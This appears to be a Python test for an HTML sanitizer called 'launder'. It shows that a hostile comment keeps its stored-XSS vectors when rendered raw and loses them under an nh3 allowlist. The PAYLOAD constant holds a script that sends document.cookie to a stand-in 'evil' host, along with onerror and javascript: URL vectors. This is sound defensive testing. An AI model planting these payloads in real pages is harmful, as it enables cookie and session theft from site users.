#!/usr/bin/env python3
"""Two-way proof for launder: a hostile comment stores XSS when rendered raw and
is neutralized by the nh3 allowlist sanitizer, while legitimate formatting
survives."""
import importlib.util
import os
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
spec = importlib.util.spec_from_file_location("launder", os.path.join(HERE, "..", "..", "src", "appsec_gates", "guards", "launder.py"))
m = importlib.util.module_from_spec(spec)
spec.loader.exec_module(m)

PAYLOAD = ('<p>Nice post! <b>really</b></p>'
           '<script>fetch("//evil/"+document.cookie)</script>'
           '<img src=x onerror="alert(document.domain)">'
           '<a href="javascript:alert(1)">click</a>')

passed = failed = 0


def check(name, cond, detail=""):
    global passed, failed
    if cond:
        print(f"  PASS: {name}"); passed += 1
    else:
        print(f"  FAIL: {name} {detail}"); failed += 1


def main():
    # 1) The attack is real: rendered raw, every vector is present.
    raw = m.render_unsafe(PAYLOAD)
    check("the attack is real: raw render keeps the <script> tag", "<script>" in raw)
    check("the attack is real: raw render keeps the onerror handler", "onerror" in raw)
    check("the attack is real: raw render keeps the javascript: URL", "javascript:" in raw.lower())

    # 2) The sanitizer removes all of them.
    clean = m.render_safe(PAYLOAD)
    check("safe render drops the <script> tag", "<script>" not in clean)
    check("safe render drops the script's payload text", "document.cookie" not in clean)
    check("safe render drops the onerror handler", "onerror" not in clean)
    check("safe render drops the javascript: URL scheme", "javascript:" not in clean.lower())

    # 3) Legitimate formatting survives.
    check("safe render keeps allowed bold text", "<b>really</b>" in clean)
    check("safe render keeps the paragraph", "Nice post!" in clean)

    # 4) A safe link is preserved with its http(s) href.
    link = m.render_safe('<a href="https://example.com">home</a>')
    check("safe render keeps an https link", 'href="https://example.com"' in link)

    print()
    print("=" * 46)
    print(f" launder html sanitization: {passed} passed, {failed} failed")
    print("=" * 46)
    return 1 if failed else 0


if __name__ == "__main__":
    sys.exit(main())
